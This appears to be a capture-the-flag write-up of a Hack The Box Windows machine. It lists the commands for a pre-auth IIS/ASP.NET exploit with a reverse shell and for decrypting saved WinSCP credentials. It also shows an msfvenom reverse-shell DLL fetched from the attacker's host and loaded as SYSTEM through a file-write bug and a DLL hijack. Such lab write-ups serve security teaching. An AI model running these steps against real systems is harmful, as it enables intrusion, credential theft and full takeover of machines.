# NemesIIS (HTB) — DarkTrust

**Difficulty:** Medium
**OS:** Windows Server 2025 Datacenter (build 10.0.26100.33296)
**IP:** 10.129.238.16
**Hostname:** DARKTRUST (workgroup, not domain-joined)

Recon → foothold → privesc, with the actual commands.

---

## Recon

```bash
nmap -A 10.129.238.16
```

Open ports:
- **443/tcp** — IIS / ASP.NET, self-signed cert `CN=DarkTrust`
- **3389/tcp** — RDP

From inside (post-foothold), netstat/firewall also showed 135, 445 (SMB), 5985 (WinRM), 47001, and dynamic RPC ports filtered from the outside.

The HTTPS site is a static "DarkTrust Advisory" vetrina (fictional AML/compliance consulting firm), with a team page listing a "Sarah Chen, Partner, Head of APAC" — a thematic hint toward the `sarah` OS account.

Added to `/etc/hosts`:
```
10.129.238.16   darktrust
```

---

## Foothold — CVE-2026-142748 (NemesIIS)

Pre-auth RCE in classic ASP.NET (.NET Framework) hosted on IIS, CVSS 9.8. Exploited via an oversized URL (>259 chars), cookieless-session token desync, and Unicode-encoded VB.NET code injection into `vbc.exe` via the ASP.NET Web Administration Tool's WinSxS copy of `default.aspx`.

WinSxS path abused:
```
x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15912.0_none_f151494915932ca3
```

Confirm the vuln and get a shell:
```bash
python3 nemesiis_exec.py https://darktrust --shell
```

Output confirmed `VULNERABLE` (injected code ran before any authentication, verified via an injected `Shared Sub New`) and dropped an interactive shell as `darktrust\svc_web`.

Get a full reverse shell instead:
```bash
nc -lvnp 4444
python3 nemesiis_exec.py https://darktrust --reverse 10.10.15.29:4444
```

Landed as `darktrust\svc_web` (IIS_IUSRS / APPPOOL\DefaultAppPool), Medium integrity. `whoami /all` showed only `SeChangeNotifyPrivilege` (enabled) — **no `SeImpersonatePrivilege`**, ruling out Potato-family privesc from this account.

### user.txt

```powershell
dir C:\Users\svc_web -Force -Recurse
```

Flag at `C:\Users\svc_web\Desktop\user.txt` — belongs to the compromised service account itself, no pivot needed for the user flag.

---

## Enumeration (dead ends, for completeness)

- `C:\inetpub\wwwroot\default.aspx` / `web.config` — static content, default config, nothing sensitive
- `C:\Users\Public\setup.ps1` — the box author's own provisioning/snapshot script (deploys the site, creates a self-signed cert, binds 443, closes 80). Not an in-game artifact.
- Scheduled tasks (`schtasks /query /fo LIST /v`) — all stock Microsoft tasks
- Non-standard services — none found
- ACLs on `C:\ProgramData`, `C:\Program Files` — default
- Sysprep/Panther logs — access denied to `svc_web`
- `C:\ProgramData\ssh`, `C:\ProgramData\VMware` — standard VMware Tools artifacts, nothing useful
- Winlogon autologon registry keys — empty, no autologon configured
- PowerShell operational event log — access denied

---

## Pivot to sarah — WinSCP saved credentials

```powershell
Get-ChildItem C:\ -Recurse -Force -ErrorAction SilentlyContinue -Include WinSCP*.ini,WinSCP.exe
```

Found a **portable WinSCP install** with a saved session, modified right after `sarah`'s account was created:
```
C:\Program Files\WinSCP\WinSCP.ini
```

```powershell
Select-String -Path "C:\Program Files\WinSCP\WinSCP.ini" -Pattern "HostName|UserName|Password|\[Sessions|MasterPassword"
```

```ini
[Sessions\sarah@dc.darktrust.htb]
HostName=dc.darktrust.htb
UserName=sarah
Password=A35C7F5C2F3D2E3D34383F72383D2E37282E292F287234283E3914061B25313F10370D32126B7DE3D1E8D8816AF182FABE53
UseMasterPassword=0
MasterPasswordVerifier=
```

`UseMasterPassword=0` → directly decryptable. WinSCP's password obfuscation is a known/public algorithm (confirmed against Metasploit's `Rex::Parser::WinSCP`):

```
decrypt_next_char(byte) = (~(byte ^ 0xA3)) & 0xFF
```

Structure: `flag` byte, then (if `flag == 0xFF`) a skip byte + a `length` byte, then `length` decrypted characters = `key + password`, where `key = username + hostname`.

Decrypting the blob above by hand (flag=0xFF, skip=0x00, length=35) gives:
```
sarahdc.darktrust.htb + eHZGymcLkQnN7!
```

→ **`sarah`'s password: `eHZGymcLkQnN7!`**

Verify / connect:
```bash
nxc rdp 10.129.238.16 -u sarah -p 'eHZGymcLkQnN7!'
xfreerdp /v:10.129.238.16 /u:sarah /p:'eHZGymcLkQnN7!' /cert:ignore
```

`sarah` is a standard RDP user (member of `Remote Desktop Users` only, not an admin, no special privileges) — this is a lateral move, not an escalation by itself.

---

## Privesc — CVE-2026-88235 "TrustFall" + WerTrigger

As `sarah`, `whoami /all` shows the same thin privilege set as `svc_web` — no direct path to SYSTEM from group membership.

**CVE-2026-88235 ("TrustFall")**: a confused-deputy bug in `TrustedInstaller`/Component-Based Servicing. The `CBS Session` COM class (`ICbsSession9`/`ICbsSession10`) grants `INTERACTIVE` users `Execute`/`ActivateLocal` rights. Any logged-in user can activate it and call `CreateExternalTransformerExecutor`, which hands back an executor that runs *inside* `TiWorker.exe` as **LocalSystem**. The executor's `Install`/`Commit` methods act on a caller-supplied, unsigned XML manifest with no validation of source/destination/plugin — giving an arbitrary file/registry copy-move-delete primitive as SYSTEM.

PoC: [`crisprss/cve-2026-88235`](https://github.com/crisprss/cve-2026-88235) (h4urek & crispr, Fudan University). Ships as a single C file (`poc.c`/`poc.h`) using raw COM vtable calls — no IDL/project file needed, so it cross-compiles cleanly with MinGW straight from Kali:

```bash
x86_64-w64-mingw32-gcc -o poc.exe poc.c -lole32 -luuid -municode
```

The second half of the chain is a classic DLL-hijack trigger: [`sailay1996/WerTrigger`](https://github.com/sailay1996/WerTrigger) abuses Windows Error Reporting (`wermgr.exe`) to load a missing `phoneinfo.dll` from `System32` **without a reboot**. Normally this needs admin rights to drop the DLL — TrustFall supplies that as an unprivileged user.

Payload:
```bash
msfvenom -p windows/x64/shell_reverse_tcp LHOST=10.10.15.29 LPORT=4445 -f dll -o phoneinfo.dll
```

Staged on the box (as `sarah`, via a quick Kali HTTP server):
```powershell
iwr http://10.10.15.29:8080/poc.exe -OutFile poc.exe
iwr http://10.10.15.29:8080/phoneinfo.dll -OutFile phoneinfo.dll
iwr http://10.10.15.29:8080/WerTrigger.exe -OutFile WerTrigger.exe
iwr http://10.10.15.29:8080/Report.wer -OutFile Report.wer
```

Step 1 — write the malicious DLL into `System32` as SYSTEM via TrustFall:
```powershell
.\poc.exe copy --src C:\Users\sarah\Desktop\tools\phoneinfo.dll --dst C:\Windows\System32\phoneinfo.dll
```
Output: every COM call returns `0x00000000`, ending in `[*] COPY DATA SUCCESS`.

Step 2 — trigger the load (with `Report.wer` in the same directory):
```powershell
.\WerTrigger.exe
```

Catch on Kali:
```bash
nc -lvnp 4445
```

```
whoami /all
> nt authority\system
```

### root.txt

```powershell
type C:\Users\Administrator\Desktop\root.txt
```

---

## Summary

| Stage | Technique |
|---|---|
| Foothold | CVE-2026-142748 (NemesIIS) — pre-auth RCE in ASP.NET/IIS |
| User | Flag on the compromised `svc_web` account itself |
| Lateral move | Saved WinSCP session for `sarah`, decrypted offline |
| Privesc | CVE-2026-88235 (TrustFall) arbitrary-file-write-as-SYSTEM + WerTrigger DLL-hijack trigger |

**Takeaways:** `SeImpersonatePrivilege` absence correctly ruled out the "default" GodPotato path for NemesIIS post-exploitation seen in the wild — the intended path here was credential reuse + a fresh, still-unpatched (at time of writing) TrustedInstaller COM confused-deputy bug. A good reminder to always check what's actually been patched (`Get-HotFix`, build/UBR) before assuming a privesc CVE applies, and that WinSCP's saved-session "encryption" is pure obfuscation, not real crypto.
